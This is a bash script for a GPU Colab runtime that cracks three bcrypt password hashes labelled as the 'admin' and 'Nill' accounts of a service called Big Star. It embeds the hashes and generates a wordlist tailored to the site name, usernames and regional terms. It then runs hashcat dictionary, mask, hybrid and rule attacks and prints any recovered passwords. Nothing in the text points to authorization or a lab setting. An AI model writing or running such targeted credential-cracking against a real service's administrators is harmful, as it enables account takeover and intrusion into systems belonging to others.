#!/usr/bin/env bash
# =============================================================================
# Big Star admin bcrypt crack — run on a GPU Colab runtime
#
#   !bash colab_crack_admin.sh
#
# Targets (bcrypt $2y$10$):
#   admin      -> unknown
#   Nill       -> unknown
#   @Baby123   -> known "@Baby123" (used to verify the pipeline works)
#
# Writes results to /content/admin.potfile and prints them at the end.
# =============================================================================
set -uo pipefail

WORK=/content/bs_crack
mkdir -p "$WORK"
cd "$WORK"

echo "== [1/6] installing hashcat + OpenCL =="
export DEBIAN_FRONTEND=noninteractive
apt-get -qq update
apt-get -qq install -y hashcat ocl-icd-libopencl1 wget python3 >/dev/null

# NVIDIA ICD for hashcat on Colab GPUs
if ldconfig -p 2>/dev/null | grep -q libnvidia-opencl.so.1; then
  mkdir -p /etc/OpenCL/vendors
  ldconfig -p | grep libnvidia-opencl.so.1 | awk '{print $NF}' | head -1 > /etc/OpenCL/vendors/nvidia.icd
  echo "NVIDIA OpenCL ICD: $(cat /etc/OpenCL/vendors/nvidia.icd)"
else
  echo "WARNING: libnvidia-opencl.so.1 not found. Installing PoCL (CPU OpenCL fallback)."
  apt-get -qq install -y pocl-opencl-icd >/dev/null
fi

hashcat -I || true

echo "== [2/6] writing targets =="
cat > targets.txt <<'EOF'
$2y$10$HN7mmZGQHOqoEEonsa6RFOCpztPd86NGwrs5eHPe4J1EqHquCtjH6
$2y$10$RXKecYjQGX19Bz.3pOsBZODvWEXDQmOnZPNAUe2Ld0C6XeMKoqsAG
$2y$10$jqgD4G0m92uvDwOIbqdt1.YNCBMSOR4w6VY8OhSJSCxbzuzKXRD8K
EOF
wc -l targets.txt

echo "== [3/6] building targeted wordlist =="
python3 - <<'PY'
bases = ['admin','Admin','ADMIN','administrator','Administrator','ADMINISTRATOR',
         'Nill','nill','NILL','nil','Nil','NIL',
         'bigstar','Bigstar','BigStar','BIGSTAR','bigstarvoice','Bigstarvoice','BigstarVoice',
         'kingstar','Kingstar','fairystar','Fairystar',
         'star','Star','voice','Voice','root','Root','superadmin','Superadmin','SuperAdmin',
         'baby','Baby','Baby123','baby123','lafanga','Lafanga','pk','PK','bd','BD',
         'bigstar786','Bigstar786','admin786','Admin786']

seps = ['', '@', '#', '_', '.', '-']
tails = ['']
tails += [str(i) for i in range(0, 1000)]              # 0..999
tails += [str(y) for y in range(1980, 2027)]           # years
tails += ['1234','12345','123456','1234567','12345678','786','786786','007','000','111','321','999',
          '2024','2025','2026','!','@','#','$','@123','@1234','@2024','@2025','@2026','!@#',
          '@786','#786','_786','786@','123@','123!','123#','@007','@999','@321','@111']
extras = ['Pakistan','pakistan','PAKISTAN','Bangladesh','bangladesh','BANGLADESH',
          'Dhaka','dhaka','Karachi','karachi','Lahore','lahore','Islamabad','islamabad',
          'Bigstar@786','Bigstar@123','Admin@786','Nill@786','Bigstar@2024','Bigstar@2025',
          '@Baby123','@baby123','Bigstar@2026','bitcoin','Bitcoin','crypto','Crypto']

words, seen = [], set()
def add(w):
    if w and w not in seen:
        seen.add(w); words.append(w)

for b in bases:
    for s in seps:
        for t in tails:
            add(b + s + t)
for w in extras:
    add(w)

# leet variants
lut = str.maketrans({'a':'@','e':'3','i':'1','l':'1','o':'0','s':'5','t':'7'})
for b in ['admin','nill','bigstar','bigstarvoice','superadmin']:
    for base in {b, b.translate(lut), b.capitalize(), b.translate(lut).capitalize()}:
        for t in ['','123','1234','@123','@1234','786','@786','2024','2025','2026']:
            add(base + t)

with open('targeted.txt','w',encoding='utf-8') as f:
    f.write('\n'.join(words) + '\n')
print('targeted candidates:', len(words))

small_bases = list(dict.fromkeys(bases + ['admin786','Admin786','bigstar786','Bigstar786',
                                          'bigstarvoice','Bigstarvoice','lafanga','Lafanga']))
with open('bases_small.txt','w',encoding='utf-8') as f:
    f.write('\n'.join(small_bases) + '\n')
print('small bases:', len(small_bases))
PY
wc -l targeted.txt

echo "== [4/6] downloading auxiliary lists =="
wget -q -O best64.rule https://raw.githubusercontent.com/hashcat/hashcat/master/rules/best64.rule || true
wget -q -O top100k.txt https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-100000.txt || true
wc -l top100k.txt 2>/dev/null || true

POT="$WORK/admin.potfile"
BASE_OPTS=(-m 3200 --potfile-path "$POT" --status --status-timer=30 -w 3 --force)

run() {
  echo
  echo "---- $*"
  hashcat "${BASE_OPTS[@]}" "$@" || true
  echo "cracked so far: $(grep -c ':' "$POT" 2>/dev/null || echo 0)"
}

echo "== [5/6] attacks =="
# 1) targeted list, no rules
run -a 0 targets.txt targeted.txt --runtime 900

# 2) common top-100k
if [ -s top100k.txt ]; then
  run -a 0 targets.txt top100k.txt --runtime 900
fi

# 3) masks around the usernames (fast, high value)
for m in 'admin?d?d?d?d' 'Admin?d?d?d?d' 'ADMIN?d?d?d?d' \
         'admin?d?d?d?d?d' 'Nill?d?d?d?d' 'nill?d?d?d?d' 'NILL?d?d?d?d' \
         'Nill?d?d?d?d?d' 'admin@?d?d?d' 'Admin@?d?d?d' 'Nill@?d?d?d' \
         'admin?d?d?d?d!' 'Nill?d?d?d?d!'; do
  run -a 3 targets.txt "$m" --runtime 600
done

# 4) hybrid: small base list + 4 digits, then + 6 digits (capped)
run -a 6 targets.txt bases_small.txt ?d?d?d?d --runtime 900
run -a 6 targets.txt bases_small.txt ?d?d?d?d?d?d --runtime 900

# 5) targeted + best64 rules (heavier; capped)
if [ -s best64.rule ]; then
  run -a 0 targets.txt targeted.txt -r best64.rule --runtime 1800
fi

echo
echo "== [6/6] results =="
hashcat -m 3200 targets.txt --show --potfile-path "$POT" || true
echo
echo "Known-good check: the @Baby123 hash should show '@Baby123'."
echo "Potfile: $POT"
echo "If the GPU was not detected (hashcat -I showed no devices), install a matching"
echo "NVIDIA OpenCL ICD or rerun on a CUDA-enabled runtime."
